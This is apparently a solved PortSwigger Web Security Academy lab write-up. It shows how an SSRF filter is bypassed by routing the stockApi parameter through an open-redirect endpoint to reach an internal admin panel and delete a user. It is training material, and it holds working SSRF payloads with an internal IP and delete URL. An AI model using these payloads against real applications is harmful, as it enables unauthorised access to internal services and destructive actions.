# SSRF with filter bypass via open redirection vulnerability

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 5 December 2026  
**Status:** Solved

---

## Lab Description

This lab has a stock check feature protected by an anti-SSRF filter.  
The filter blocks requests that target internal IP addresses directly.

There is also an open redirection vulnerability on the application that can be used to bypass the filter.

The goal is to delete the user `carlos`.

---

## Tools Used

- Burp Suite Community Edition (Proxy + Repeater)

---

## Solution Steps

### 1. Identify the vulnerable parameter

The stock check request contains:

```http
POST /product/stock HTTP/2
...
stockApi=...
```

Direct requests to internal addresses (e.g. `http://192.168.0.12:8080/admin`) are blocked by the filter.

### 2. Discover the open redirection

The application has an open redirection endpoint:

```
/product/nextProduct?path=...
```

When you request:

```http
GET /product/nextProduct?path=http://192.168.0.12:8080/admin
```

the server responds with a **302** redirect to the internal URL.

### 3. Bypass the filter using the open redirect

Instead of putting the internal URL directly into `stockApi`, put the open-redirect URL:

```http
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin
```

The anti-SSRF filter sees only an internal application path and allows the request.  
The application then follows the redirect and reaches the admin panel.

### 4. Delete carlos

```http
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

The lab is solved.

---

## Why the Payload Works

The filter only inspects the initial URL supplied in `stockApi`.  
Because the open-redirect path is considered “safe”, the request is allowed.  
The server then follows the 302 redirect and performs the SSRF against the internal admin interface.

This is a classic example of combining an open redirection with an SSRF filter bypass.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### Deleting carlos

![Delete carlos](02-delete-carlos.png)

### Accessing admin via open redirect

![Admin access](03-admin-via-open-redirect.png)

### Open redirect (302)

![Open redirect](04-open-redirect-302.png)

### Direct internal URL blocked

![Blacklist blocked](05-blacklist-blocked.png)

---

## Key Takeaways

- Open redirection vulnerabilities can be used to bypass SSRF filters.
- Filters that only check the first hop are insufficient.
- Always test whether the application follows redirects after the initial request.

---

## References

- [PortSwigger – Server-side request forgery (SSRF)](https://portswigger.net/web-security/ssrf)
- [Lab link](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection)
